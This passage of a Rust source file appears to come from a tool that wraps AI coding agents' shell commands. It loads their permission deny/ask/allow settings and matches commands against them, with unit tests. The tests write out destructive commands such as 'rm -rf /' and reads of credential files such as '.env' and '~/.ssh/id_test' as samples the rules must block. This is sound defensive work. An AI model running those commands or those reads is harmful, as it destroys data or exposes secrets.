}

fn resolve_operand_path(
    operand: &ReadOperand,
    cwd: &str,
    home: Option<&str>,
) -> Result<String, ()> {
    let expanded = if operand.raw.starts_with('~') {
        if operand.text == "~" {
            home.ok_or(())?.to_string()
        } else if let Some(rest) = operand.text.strip_prefix("~/") {
            format!("{}/{}", home.ok_or(())?.trim_end_matches('/'), rest)
        } else {
            // `~user` needs the system account database; leave it for the host.
            return Err(());
        }
    } else {
        operand.text.clone()
    };
    let combined = if is_shell_absolute(&expanded) {
        expanded
    } else {
        format!("{}/{}", cwd.trim_end_matches('/'), expanded)
    };
    normalize_absolute_posix(&combined).ok_or(())
}

fn is_shell_absolute(path: &str) -> bool {
    if !cfg!(windows) {
        return path.starts_with('/');
    }
    let path = path.replace('\\', "/");
    path.starts_with('/') || has_windows_drive_prefix(&path)
}

fn has_windows_drive_prefix(path: &str) -> bool {
    let bytes = path.as_bytes();
    bytes.len() >= 3 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' && bytes[2] == b'/'
}

fn normalize_path_string(path: &Path) -> Option<String> {
    normalize_absolute_posix(path.to_string_lossy().as_ref())
}

/// Normalize a rule pattern without turning backslashes into separators:
/// in a gitignore pattern they are escapes, even though Windows paths are
/// otherwise written in POSIX form for these rules.
fn normalize_pattern_absolute_posix(input: &str) -> Option<String> {
    normalize_absolute_posix_in(input, false)
}

/// Lexical absolute-path normalization that does not require the path to
/// exist. Windows drive paths are represented in the same `/c/...` spelling
/// Claude's `//c/...` rule syntax uses, so one matcher serves both spellings.
fn normalize_absolute_posix(input: &str) -> Option<String> {
    normalize_absolute_posix_in(input, cfg!(windows))
}

fn normalize_absolute_posix_in(input: &str, windows_separators: bool) -> Option<String> {
    let mut input = if windows_separators {
        input.replace('\\', "/")
    } else {
        input.to_string()
    };
    if has_windows_drive_prefix(&input) {
        let drive = input.as_bytes()[0].to_ascii_lowercase() as char;
        input = format!("/{drive}{}", &input[2..]);
    }
    if !input.starts_with('/') {
        return None;
    }
    let mut parts = Vec::new();
    for part in input.split('/') {
        match part {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            part => parts.push(part),
        }
    }
    if parts.is_empty() {
        Some("/".to_string())
    } else {
        Some(format!("/{}", parts.join("/")))
    }
}

/// Assemble the settings paths for a project root and a resolved Claude config dir.
///
/// `claude_dir` is already resolved, so it honors `CLAUDE_CONFIG_DIR` when set.
#[cfg(test)]
fn get_settings_paths_from(
    project_root: Option<PathBuf>,
    claude_dir: Option<PathBuf>,
) -> Vec<PathBuf> {
    let mut paths = Vec::new();

    if let Some(root) = project_root {
        paths.push(root.join(CLAUDE_DIR).join(SETTINGS_JSON));
        paths.push(root.join(CLAUDE_DIR).join(SETTINGS_LOCAL_JSON));
    }
    if let Some(claude_dir) = claude_dir {
        paths.push(claude_dir.join(SETTINGS_JSON));
        paths.push(claude_dir.join(SETTINGS_LOCAL_JSON));
    }

    paths
}

enum JsonRead {
    Missing,
    Parsed(Value),
    Error,
}

fn read_json(path: &std::path::Path) -> JsonRead {
    let content = match std::fs::read_to_string(path) {
        Ok(content) => content,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return JsonRead::Missing,
        Err(e) => {
            eprintln!(
                "[rtk] warning: failed to read permissions from {}: {}",
                path.display(),
                e
            );
            return JsonRead::Error;
        }
    };
    if content.trim().is_empty() {
        return JsonRead::Missing;
    }
    match crate::core::utils::from_json_str::<Value>(&content) {
        Ok(v) => JsonRead::Parsed(v),
        Err(_) => {
            eprintln!(
                "[rtk] warning: failed to parse permissions from {}",
                path.display()
            );
            JsonRead::Error
        }
    }
}

fn append_wrapped_rules(rules_value: Option<&Value>, prefixes: &[&str], target: &mut Vec<String>) {
    let Some(arr) = rules_value.and_then(|v| v.as_array()) else {
        return;
    };
    for rule in arr.iter().filter_map(|r| r.as_str()) {
        for pre in prefixes {
            let bare = &pre[..pre.len() - 1];
            if rule == bare {
                target.push("*".to_string());
                break;
            }
            if let Some(inner) = rule.strip_prefix(pre).and_then(|s| s.strip_suffix(')')) {
                target.push(inner.to_string());
                break;
            }
        }
    }
}

// Global config only. RTK auto-allows only the globally-trusted subset; anything
// else defers to the host, which applies its own project config and folder-trust.
// This keeps RTK's allow set a subset of the host's — never more permissive.
fn global_config(dir: &str, file: &str) -> JsonRead {
    let Some(home) = user_dirs::home() else {
        return JsonRead::Missing;
    };
    read_json(&home.join(dir).join(file))
}

fn load_cursor_rules() -> (Vec<String>, Vec<String>, Vec<String>) {
    let mut deny = Vec::new();
    let mut allow = Vec::new();
    match global_config(CURSOR_DIR, "cli-config.json") {
        JsonRead::Error => deny.push("*".to_string()),
        JsonRead::Parsed(json) => {
            if let Some(perms) = json.get("permissions") {
                append_wrapped_rules(perms.get("deny"), &["Shell("], &mut deny);
                append_wrapped_rules(perms.get("allow"), &["Shell("], &mut allow);
            }
        }
        JsonRead::Missing => {}
    }
    (deny, Vec::new(), allow)
}

// Gemini honors project `.gemini/settings.json` when the folder is trusted.
// folderTrust is off by default (folder trusted); when on, a folder is trusted
// only via GEMINI_CLI_TRUST_WORKSPACE here (dialog-only trust is treated as
// untrusted → global, which is safe: never more permissive than the host).
// An unreadable or unparseable global file hides whether folderTrust is on, so
// without the trust env it yields no rules at all rather than letting the
// project file's apply. The env trusts the workspace whatever the global file
// says, so with it set a parseable project file still applies. The project
// file replaces the global one, so a global file rtk cannot read or parse only
// matters when no parseable project file is found: then no rules load instead
// of the global file's.
fn gemini_settings() -> Option<Value> {
    gemini_settings_from(
        global_config(GEMINI_DIR, SETTINGS_JSON),
        user_env::var("GEMINI_CLI_TRUST_WORKSPACE").as_deref() == Some("true"),
        find_project_root,
    )
}

fn gemini_settings_from(
    global: JsonRead,
    trusted_by_env: bool,
    project_root: impl FnOnce() -> Option<PathBuf>,
) -> Option<Value> {
    let global_value = match &global {
        JsonRead::Parsed(value) => Some(value),
        JsonRead::Missing => None,
        JsonRead::Error if !trusted_by_env => return None,
        JsonRead::Error => None,
    };
    let trusted = trusted_by_env
        || !global_value
            .and_then(|j| {
                j.pointer("/security/folderTrust/enabled")
                    .and_then(Value::as_bool)
            })
            .unwrap_or(false);
    if trusted
        && let Some(root) = project_root()
        && let JsonRead::Parsed(v) = read_json(&root.join(GEMINI_DIR).join(SETTINGS_JSON))
    {
        return Some(v);
    }
    match global {
        JsonRead::Parsed(value) => Some(value),
        JsonRead::Missing | JsonRead::Error => None,
    }
}

fn load_gemini_rules() -> (Vec<String>, Vec<String>, Vec<String>) {
    let mut ask = Vec::new();
    let mut allow = Vec::new();
    let shells = ["run_shell_command(", "ShellTool("];
    if let Some(tools) = gemini_settings().as_ref().and_then(|j| j.get("tools")) {
        append_wrapped_rules(tools.get("allowed"), &shells, &mut allow);
        append_wrapped_rules(tools.get("confirmationRequired"), &shells, &mut ask);
    }
    (Vec::new(), ask, allow)
}

// All four Droid settings scopes: user (honoring $FACTORY_HOME_OVERRIDE) and
// project `.factory/`, each with settings.json + settings.local.json
// (docs.factory.ai/cli/configuration/settings). Missing files are skipped.
fn droid_settings_scopes() -> (Vec<Value>, bool) {
    let mut dirs_to_read = Vec::new();
    if let Some(home) = user_dirs::env_path(DROID_HOME_ENV)
        .filter(|value| !value.is_empty())
        .map(PathBuf::from)
        .or_else(user_dirs::home)
    {
        dirs_to_read.push(home.join(DROID_DIR));
    }
    if let Some(root) = find_project_root() {
        dirs_to_read.push(root.join(DROID_DIR));
    }

    let mut scopes = Vec::new();
    let mut failed = false;
    for dir in dirs_to_read {
        for file in [DROID_SETTINGS_FILE, SETTINGS_LOCAL_JSON] {
            match read_json(&dir.join(file)) {
                JsonRead::Parsed(value) => scopes.push(value),
                JsonRead::Missing => {}
                JsonRead::Error => failed = true,
            }
        }
    }
    (scopes, failed)
}

/// Deny-only: `commandDenylist`/`commandBlocklist` → deny, so RTK steps aside
/// and Droid's native confirm/block fires on the original command (rewriting
/// first would dodge Droid's own pattern matching). Entries are unioned across
/// scopes — a spurious step-aside is safe, a missed entry reopens the dodge.
/// No allow rules: RTK never asserts a decision for a command it renames to
/// `rtk …`, and Droid's built-in defaults are not mirrored (they would drift).
fn load_droid_rules() -> (Vec<String>, Vec<String>, Vec<String>) {
    let (scopes, failed) = droid_settings_scopes();
    if failed {
        return (vec!["*".to_string()], Vec::new(), Vec::new());
    }
    droid_rules_from_settings(&scopes)
}

pub(crate) fn droid_rules_from_settings(
    scopes: &[Value],
) -> (Vec<String>, Vec<String>, Vec<String>) {
    let mut deny = Vec::new();
    for settings in scopes {
        for key in ["commandBlocklist", "commandDenylist"] {
            let Some(arr) = settings.get(key).and_then(Value::as_array) else {
                continue;
            };
            deny.extend(
                arr.iter()
                    .filter_map(Value::as_str)
                    .map(str::trim)
                    .filter(|rule| !rule.is_empty())
                    .map(String::from),
            );
        }
    }
    (deny, Vec::new(), Vec::new())
}

/// Locate the project root by walking up from CWD looking for `.claude/`.
///
/// Falls back to `git rev-parse --show-toplevel` if not found via directory walk.
fn find_project_root() -> Option<PathBuf> {
    user_dirs::project_root(CLAUDE_DIR)
}

/// Extract the pattern string from inside `Bash(pattern)`.
///
/// Returns the original string unchanged if it does not match the expected format.
pub(crate) fn extract_bash_pattern(rule: &str) -> &str {
    if let Some(inner) = rule.strip_prefix("Bash(")
        && let Some(pattern) = inner.strip_suffix(')')
    {
        return pattern;
    }
    rule
}

/// Check if `cmd` matches a Claude Code permission pattern.
///
/// `split_for_permissions` does not treat `{`/`}` as boundaries, so
/// `... && { rm -rf / ; }` arrives as `{ rm -rf /` and no exact deny pattern
/// matches it.
///
/// Deny and ask only, never allow: stripping can only make a rule fire on more
/// segments, so a verdict can get stricter but never looser. On the allow side
/// it would let `{ ls` inherit an `ls` rule and turn a prompt into an
/// auto-approve.
fn strip_grammar_residue(segment: &str) -> &str {
    let mut rest = segment.trim();
    loop {
        // Only a standalone word is grammar. `!rm` is history expansion, not
        // negation, and `{foo` is a brace expansion, not a group.
        let stripped = match rest.split_once([' ', '\t']) {
            Some(("{" | "}" | "!" | "(" | ")", tail)) => tail,
            _ => return rest,
        };
        let next = stripped.trim_start();
        if next == rest {
            return rest;
        }
        rest = next;
    }
}

/// One space between words, line continuations elided.
///
/// Shares the lexer's word-boundary definition rather than
/// `str::split_whitespace()`, so a bare `\r` in a command never collapses into
/// a space.
///
/// A line continuation goes first: bash elides `\<newline>` entirely and joins
/// the words either side, so splitting on the newline alone would leave a
/// stray `\` in front of the command that no pattern matches. Only the LF
/// form: against CRLF the backslash escapes the `\r` and the `\n` still
/// terminates the command, in bash and in the lexer alike, so the words either
/// side are already separate segments.
fn normalize_command_text(text: &str) -> String {
    text.replace("\\\n", "")
        .split(is_word_boundary_whitespace)
        .filter(|part| !part.is_empty())
        .collect::<Vec<_>>()
        .join(" ")
}

/// Pattern forms:
/// - `*` → matches everything
/// - `prefix:*` or `prefix *` (trailing `*`, no other wildcards) → prefix match with word boundary
/// - `* suffix`, `pre * suf` → glob matching where `*` matches any sequence of characters
/// - `pattern` → exact match or prefix match (cmd must equal pattern or start with `{pattern} `)
pub(crate) fn command_matches_pattern(cmd: &str, pattern: &str) -> bool {
    let cmd_norm = normalize_command_text(cmd);
    let pattern_norm = normalize_command_text(pattern);
    let cmd = cmd_norm.as_str();
    let pattern = pattern_norm.as_str();

    // 1. Global wildcard
    if pattern == "*" {
        return true;
    }

    // 2. Trailing-only wildcard: fast path with word-boundary preservation
    //    Handles: "git push*", "git push *", "sudo:*"
    if let Some(p) = pattern.strip_suffix('*') {
        let prefix = p.trim_end_matches(':').trim_end();
        // Bug 2 fix: after stripping, if prefix is empty or just wildcards, match everything
        if prefix.is_empty() || prefix == "*" {
            return true;
        }
        // No other wildcards in prefix -> use word-boundary fast path
        if !prefix.contains('*') {
            return cmd == prefix || cmd.starts_with(&format!("{} ", prefix));
        }
        // Prefix still contains '*' -> fall through to glob matching
    }

    // 3. Complex wildcards (leading, middle, multiple): glob matching
    if pattern.contains('*') {
        return glob_matches(cmd, pattern);
    }

    // 4. No wildcard: exact match or prefix with word boundary
    cmd == pattern || cmd.starts_with(&format!("{} ", pattern))
}

/// Glob-style matching where `*` matches any character sequence (including empty).
///
/// Colon syntax normalized: `sudo:*` treated as `sudo *` for word separation.
fn glob_matches(cmd: &str, pattern: &str) -> bool {
    // Normalize colon-wildcard syntax: "sudo:*" -> "sudo *", "*:rm" -> "* rm"
    let normalized = pattern.replace(":*", " *").replace("*:", "* ");
    let parts: Vec<&str> = normalized.split('*').collect();

    // All-stars pattern (e.g. "***") matches everything
    if parts.iter().all(|p| p.is_empty()) {
        return true;
    }

    let mut search_from = 0;

    for (i, part) in parts.iter().enumerate() {
        if part.is_empty() {
            continue;
        }

        if i == 0 {
            // First segment: must be prefix (pattern doesn't start with *)
            if !cmd.starts_with(part) {
                return false;
            }
            search_from = part.len();
        } else if i == parts.len() - 1 {
            // Last segment: must be suffix (pattern doesn't end with *)
            if !cmd[search_from..].ends_with(*part) {
                return false;
            }
        } else {
            // Middle segment: find next occurrence.
            // Also accept end-of-string when the segment ends with whitespace — this
            // handles commands that terminate at the middle token without trailing args,
            // e.g. "git -C * diff:*" should match bare "git -C /path diff" (#1105).
            let remaining = &cmd[search_from..];
            if let Some(pos) = remaining.find(*part) {
                search_from += pos + part.len();
            } else {
                let trimmed = part.trim_end();
                if !trimmed.is_empty() && remaining.ends_with(trimmed) {
                    search_from += remaining.len();
                } else {
                    return false;
                }
            }
        }
    }

    true
}

fn split_compound_command(cmd: &str) -> Vec<&str> {
    split_for_permissions(cmd)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn read_rule(pattern: &str) -> ReadDenyRule {
        ReadDenyRule {
            pattern: pattern.to_string(),
            anchor: PathBuf::from("/repo"),
        }
    }

    fn scan_read(cmd: &str, rules: &[ReadDenyRule]) -> ReadScan {
        scan_read_command(
            cmd,
            rules,
            Path::new("/repo"),
            Some(Path::new("/home/user")),
        )
    }

    #[test]
    fn read_rules_are_collected_from_deny_only() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let path = tmp.path().join("settings.json");
        std::fs::write(
            &path,
            r#"{"permissions":{
                "deny":["Read(./.env)","Read","Bash(cat *)"],
                "ask":["Read(./ask-only)"],
                "allow":["Read(./allow-only)"]
            }}"#,
        )
        .expect("write settings");
        let files = vec![SettingsFile {
            read_anchor: tmp.path().to_path_buf(),
            path,
        }];
        let mut scan = SettingsScan::default();
        let _ = load_permission_rules_tracking_files(&files, &mut scan);
        assert_eq!(
            scan.read_deny_rules,
            vec![
                ReadDenyRule {
                    pattern: "./.env".to_string(),
                    anchor: tmp.path().to_path_buf(),
                },
                ReadDenyRule {
                    pattern: "//**".to_string(),
                    anchor: tmp.path().to_path_buf(),
                },
            ]
        );
    }

    #[test]
    fn claude_settings_files_include_the_managed_settings_file() {
        assert!(get_settings_files().iter().any(|file| {
            file.path
                .file_name()
                .is_some_and(|n| n == "managed-settings.json")
        }));
    }

    #[test]
    fn read_scan_matches_static_file_operands() {
        let rules = vec![read_rule("//**/.env"), read_rule("~/.ssh/**")];
        for cmd in [
            "cat .env",
            "cat ./.env",
            "cat sub/../.env",
            "cat /repo/.env",
            "printf key | cat .env",
            "head -5 .env",
            "grep KEY .env",
            "rg KEY .env",
            "wc -l .env",
            "cat ~/.ssh/id_test",
        ] {
            assert_eq!(scan_read(cmd, &rules), ReadScan::Denied, "{cmd}");
        }
        assert_eq!(scan_read("cat README.md", &rules), ReadScan::Clear);
    }

    #[test]
    fn read_scan_sees_redirection_and_file_flag_values() {
        let rules = vec![read_rule("//**/.env")];
        for cmd in [
            "cat < .env",
            "cat<.env",
            "wc -l < .env",
            "grep -f .env x",
            "grep -f.env x",
            "rg --file=.env",
            "rg --file=.env x",
            "rg --file .env",
            "rg --file .env x",
        ] {
            assert_eq!(scan_read(cmd, &rules), ReadScan::Denied, "{cmd}");
        }
    }

    #[test]
    fn a_heredoc_delimiter_is_not_a_file_operand() {
        let rules = vec![read_rule("//**/EOF")];
        assert_eq!(scan_read("cat <<EOF", &rules), ReadScan::Clear);
    }

    #[test]
    fn read_scan_defers_runtime_expansion() {
        let rules = vec![read_rule("//**/.env"), read_rule("~/.ssh/**")];
        for cmd in [
            "cat $HOME/.ssh/id_test",
            "cat .e*",
            "cat {.env,foo}",
            "cat \"$(echo .env)\"",
        ] {
            assert_eq!(scan_read(cmd, &rules), ReadScan::Unresolved, "{cmd}");
        }
        assert_eq!(
            scan_read("cat '$HOME/.ssh/id_test'", &rules),
            ReadScan::Clear
        );
    }

    #[test]
    fn a_bare_read_rule_denies_every_file_operand() {
        assert_eq!(
            scan_read("cat README.md", &[read_rule("//**")]),
            ReadScan::Denied
        );
    }

    #[test]
    fn read_scan_is_clear_without_read_rules() {
        assert_eq!(scan_read("cat $HOME/.ssh/id_test", &[]), ReadScan::Clear);
    }

    #[test]
    fn read_rule_relative_forms_use_claude_gitignore_semantics() {
        assert_eq!(
            scan_read("cat sub/.env", &[read_rule(".env")]),
            ReadScan::Denied
        );
        assert_eq!(
            scan_read("cat .env", &[read_rule("./.env")]),
            ReadScan::Denied
        );
        assert_eq!(
            scan_read("cat sub/secrets/key", &[read_rule("secrets/**")]),
            ReadScan::Denied
        );
    }

    #[test]
    fn read_rule_slash_form_is_settings_anchored() {
        let rules = vec![read_rule("/secrets/**")];
        assert_eq!(scan_read("cat secrets/key", &rules), ReadScan::Denied);
        assert_eq!(scan_read("cat sub/secrets/key", &rules), ReadScan::Clear);
    }

    #[test]
    fn test_get_settings_paths_uses_the_resolved_claude_dir() {
        let project = PathBuf::from("/workspace/project");
        let profile = PathBuf::from("/profiles/work/.claude");

        let paths = get_settings_paths_from(Some(project.clone()), Some(profile.clone()));

        assert_eq!(
            paths,
            vec![
                project.join(CLAUDE_DIR).join(SETTINGS_JSON),
                project.join(CLAUDE_DIR).join(SETTINGS_LOCAL_JSON),
                profile.join(SETTINGS_JSON),
                profile.join(SETTINGS_LOCAL_JSON),
            ]
        );
    }

    #[test]
    fn test_get_settings_paths_without_a_claude_dir() {
        let project = PathBuf::from("/workspace/project");

        let paths = get_settings_paths_from(Some(project.clone()), None);

        assert_eq!(
            paths,
            vec![
                project.join(CLAUDE_DIR).join(SETTINGS_JSON),
                project.join(CLAUDE_DIR).join(SETTINGS_LOCAL_JSON),
            ]
        );
    }

    fn rules_from_files(files: &[(&str, Option<&str>)]) -> (Vec<String>, Vec<String>, Vec<String>) {
        let tmp = tempfile::tempdir().expect("tempdir");
        let paths: Vec<PathBuf> = files
            .iter()
            .map(|(name, content)| {
                let path = tmp.path().join(name);
                match content {
                    Some(content) => std::fs::write(&path, content).expect("write settings"),
                    // A directory in place of the file: it exists but cannot be read.
                    None => std::fs::create_dir(&path).expect("mkdir settings"),
                }
                path
            })
            .collect();
        load_permission_rules_from(&paths)
    }

    #[test]
    fn test_valid_settings_file_rules_apply() {
        let (deny, ask, allow) = rules_from_files(&[(
            "settings.json",
            Some(r#"{"permissions":{"deny":["Bash(git push *)"]}}"#),
        )]);
        assert_eq!(
            check_command_with_rules("git push origin main", &deny, &ask, &allow),
            PermissionVerdict::Deny
        );
        assert_eq!(
            check_command_with_rules("git status", &deny, &ask, &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_unparseable_settings_file_fails_closed_to_ask() {
        let (deny, ask, allow) = rules_from_files(&[
            (
                "settings.json",
                Some(r#"{"permissions":{"deny":["Bash(git push *)"],}}"#),
            ),
            (
                "settings.local.json",
                Some(r#"{"permissions":{"allow":["Bash(git status)"]}}"#),
            ),
        ]);
        assert_eq!(
            check_command_with_rules("git push origin main", &deny, &ask, &allow),
            PermissionVerdict::Ask
        );
        assert_eq!(
            check_command_with_rules("git status", &deny, &ask, &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_unreadable_settings_file_fails_closed_to_ask() {
        let (deny, ask, allow) = rules_from_files(&[("settings.json", None)]);
        assert_eq!(
            check_command_with_rules("git push origin main", &deny, &ask, &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_unreadable_settings_file_keeps_other_files_deny_rules() {
        let (deny, ask, allow) = rules_from_files(&[
            ("settings.json", None),
            (
                "settings.local.json",
                Some(r#"{"permissions":{"deny":["Bash(rm *)"]}}"#),
            ),
        ]);
        assert_eq!(
            check_command_with_rules("rm -rf build", &deny, &ask, &allow),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_unparseable_settings_file_keeps_other_files_deny_rules() {
        let (deny, ask, allow) = rules_from_files(&[
            (
                "settings.json",
                Some(r#"{"permissions":{"deny":["Bash(git push *)"],}}"#),
            ),
            (
                "settings.local.json",
                Some(r#"{"permissions":{"deny":["Bash(rm *)"]}}"#),
            ),
        ]);
        assert_eq!(
            check_command_with_rules("rm -rf build", &deny, &ask, &allow),
            PermissionVerdict::Deny
        );
        assert_eq!(
            check_command_with_rules("git push origin main", &deny, &ask, &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_missing_and_empty_settings_files_add_no_rules() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let empty = tmp.path().join("settings.local.json");
        std::fs::write(&empty, "  \n").expect("write settings");
        let (deny, ask, allow) =
            load_permission_rules_from(&[tmp.path().join("settings.json"), empty]);
        assert!(deny.is_empty() && ask.is_empty() && allow.is_empty());
    }

    #[test]
    fn test_bom_only_settings_file_adds_no_rules() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let bom_empty = tmp.path().join("settings.local.json");
        std::fs::write(&bom_empty, b"\xEF\xBB\xBF").expect("write settings");
        let (deny, ask, allow) = load_permission_rules_from(&[bom_empty]);
        assert!(deny.is_empty() && ask.is_empty() && allow.is_empty());

        let bom_whitespace = tmp.path().join("settings.json");
        std::fs::write(&bom_whitespace, b"\xEF\xBB\xBF   \r\n").expect("write settings");
        let (deny, ask, allow) = load_permission_rules_from(&[bom_whitespace]);
        assert!(deny.is_empty() && ask.is_empty() && allow.is_empty());
    }

    #[test]
    fn test_not_a_directory_settings_file_adds_no_rules() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let file_path = tmp.path().join("not_a_dir");
        std::fs::write(&file_path, "regular file content").expect("write file");
        let settings_path = file_path.join("settings.json");
        let (deny, ask, allow) = load_permission_rules_from(&[settings_path]);
        assert!(deny.is_empty() && ask.is_empty() && allow.is_empty());
    }

    /// `claude_hook_deny_rules` permits the fish wrap only when the scan saw
    /// every file and no deny entry. A path under a regular file, or a file
    /// holding nothing but a BOM and whitespace, hides no rule and must keep
    /// the scan attested; a file RTK could not read or parse must not.
    #[test]
    fn test_files_holding_no_rules_leave_the_settings_scan_attested() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let dir = |name: &str| {
            let dir = tmp.path().join(name);
            std::fs::create_dir(&dir).expect("create dir");
            dir
        };
        let scan_of = |path: &std::path::Path| {
            let mut scan = SettingsScan::default();
            let rules = load_permission_rules_tracking(&[path.to_path_buf()], &mut scan);
            (rules, scan)
        };

        let not_a_dir = tmp.path().join(".claude");
        std::fs::write(&not_a_dir, "regular file content").expect("write file");
        let bom = dir("bom").join("settings.local.json");
        std::fs::write(&bom, b"\xEF\xBB\xBF").expect("write settings");
        let bom_whitespace = dir("bom_whitespace").join("settings.local.json");
        std::fs::write(&bom_whitespace, b"\xEF\xBB\xBF  \r\n").expect("write settings");
        for path in [not_a_dir.join("settings.json"), bom, bom_whitespace] {
            let (_, scan) = scan_of(&path);
            assert!(scan.every_file_read, "{} marked unread", path.display());
        }

        let unparseable = dir("unparseable").join("settings.json");
        std::fs::write(&unparseable, b"\xEF\xBB\xBF{").expect("write settings");
        let unreadable = dir("unreadable").join("settings.json");
        std::fs::create_dir(&unreadable).expect("create dir");
        for path in [unparseable, unreadable] {
            let (_, scan) = scan_of(&path);
            assert!(!scan.every_file_read, "{} marked read", path.display());
        }

        let bom_deny = dir("bom_deny").join("settings.json");
        std::fs::write(
            &bom_deny,
            b"\xEF\xBB\xBF{\"permissions\":{\"deny\":[\"Bash(rm *)\"]}}",
        )
        .expect("write settings");
        let ((deny, _, _), scan) = scan_of(&bom_deny);
        assert_eq!(deny, ["rm *"], "a BOM before rules dropped them");
        assert!(scan.every_file_read, "a BOM before rules marked unread");
        assert!(scan.any_deny_entry, "a BOM before rules hid the deny");
    }

    #[test]
    fn test_parse_bash_pattern() {
        assert_eq!(
            extract_bash_pattern("Bash(git push --force)"),
            "git push --force"
        );
        assert_eq!(extract_bash_pattern("Bash(*)"), "*");
        assert_eq!(extract_bash_pattern("Bash(sudo:*)"), "sudo:*");
        assert_eq!(extract_bash_pattern("Read(**/.env*)"), "Read(**/.env*)"); // unchanged
    }

    #[test]
    fn test_exact_match() {
        assert!(command_matches_pattern(
            "git push --force",
            "git push --force"
        ));
    }

    #[test]
    fn test_wildcard_colon() {
        assert!(command_matches_pattern("sudo rm -rf /", "sudo:*"));
    }

    #[test]
    fn test_no_match() {
        assert!(!command_matches_pattern("git status", "git push --force"));
    }

    #[test]
    fn test_deny_precedence_over_ask() {
        let deny = vec!["git push --force".to_string()];
        let ask = vec!["git push --force".to_string()];
        assert_eq!(
            check_command_with_rules("git push --force", &deny, &ask, &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_non_bash_rules_ignored() {
        assert_eq!(extract_bash_pattern("Read(**/.env*)"), "Read(**/.env*)");

        // With empty rule sets, verdict is Default (not Allow).
        assert_eq!(
            check_command_with_rules("cat .env", &[], &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_empty_permissions() {
        // No rules at all → Default (ask), not Allow.
        assert_eq!(
            check_command_with_rules("git push --force", &[], &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_prefix_match() {
        assert!(command_matches_pattern(
            "git push --force origin main",
            "git push --force"
        ));
    }

    #[test]
    fn test_wildcard_all() {
        assert!(command_matches_pattern("anything at all", "*"));
        assert!(command_matches_pattern("", "*"));
    }

    #[test]
    fn test_no_partial_word_match() {
        // "git push --forceful" must NOT match pattern "git push --force".
        assert!(!command_matches_pattern(
            "git push --forceful",
            "git push --force"
        ));
    }

    #[test]
    fn test_extra_whitespace_still_matches() {
        assert!(command_matches_pattern("git  push", "git push"));
        assert!(command_matches_pattern("git\tpush origin", "git push"));
        assert!(command_matches_pattern(
            "git   push   --force",
            "git push --force"
        ));
    }

    #[test]
    fn test_extra_whitespace_deny_not_evaded() {
        let deny = vec!["git push".to_string()];
        assert_eq!(
            check_command_with_rules("git  push origin main", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_extra_whitespace_preserves_word_boundary() {
        assert!(!command_matches_pattern(
            "git  push  --forceful",
            "git push --force"
        ));
        assert!(!command_matches_pattern("sudoedit /etc/hosts", "sudo:*"));
    }

    #[test]
    fn test_compound_command_deny() {
        let deny = vec!["git push --force".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push --force", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_compound_command_ask() {
        let ask = vec!["git push".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push origin main", &[], &ask, &[]),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_compound_command_deny_overrides_ask() {
        let deny = vec!["git push --force".to_string()];
        let ask = vec!["git status".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push --force", &deny, &ask, &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_quoted_operators_not_split() {
        // "&&" inside quotes must NOT cause a split — old naive splitter got this wrong
        let deny = vec!["git push --force".to_string()];
        assert_eq!(
            check_command_with_rules(r#"echo "git push --force && danger""#, &deny, &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_pipe_segments_checked() {
        let deny = vec!["rm -rf".to_string()];
        assert_eq!(
            check_command_with_rules("cat file | rm -rf /", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_stderr_pipe_segments_checked() {
        let deny = vec!["rm -rf".to_string()];
        assert_eq!(
            check_command_with_rules("cat file |& rm -rf /", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_ask_verdict() {
        let ask = vec!["git push".to_string()];
        assert_eq!(
            check_command_with_rules("git push origin main", &[], &ask, &[]),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_sudo_wildcard_no_false_positive() {
        // "sudoedit" must NOT match "sudo:*" (word boundary respected).
        assert!(!command_matches_pattern("sudoedit /etc/hosts", "sudo:*"));
    }

    // Bug 2: *:* catch-all must match everything
    #[test]
    fn test_star_colon_star_matches_everything() {
        assert!(command_matches_pattern("rm -rf /", "*:*"));
        assert!(command_matches_pattern("git push --force", "*:*"));
        assert!(command_matches_pattern("anything", "*:*"));
    }

    // Bug 3: leading wildcard — positive
    #[test]
    fn test_leading_wildcard() {
        assert!(command_matches_pattern("git push --force", "* --force"));
        assert!(command_matches_pattern("npm run --force", "* --force"));
    }

    // Bug 3: leading wildcard — negative (suffix anchoring)
    #[test]
    fn test_leading_wildcard_no_partial() {
        assert!(!command_matches_pattern("git push --forceful", "* --force"));
        assert!(!command_matches_pattern("git push", "* --force"));
    }

    // Bug 3: middle wildcard — positive
    #[test]
    fn test_middle_wildcard() {
        assert!(command_matches_pattern("git push main", "git * main"));
        assert!(command_matches_pattern("git rebase main", "git * main"));
    }

    // Bug 3: middle wildcard — negative
    #[test]
    fn test_middle_wildcard_no_match() {
        assert!(!command_matches_pattern("git push develop", "git * main"));
    }

    // Bug 3: middle wildcard at end-of-command (no trailing args) — #1105
    #[test]
    fn test_middle_wildcard_at_end_of_command() {
        // "git -C * diff:*" should match bare "git -C /path diff" (no trailing flags)
        assert!(command_matches_pattern(
            "git -C /path diff",
            "git -C * diff:*"
        ));
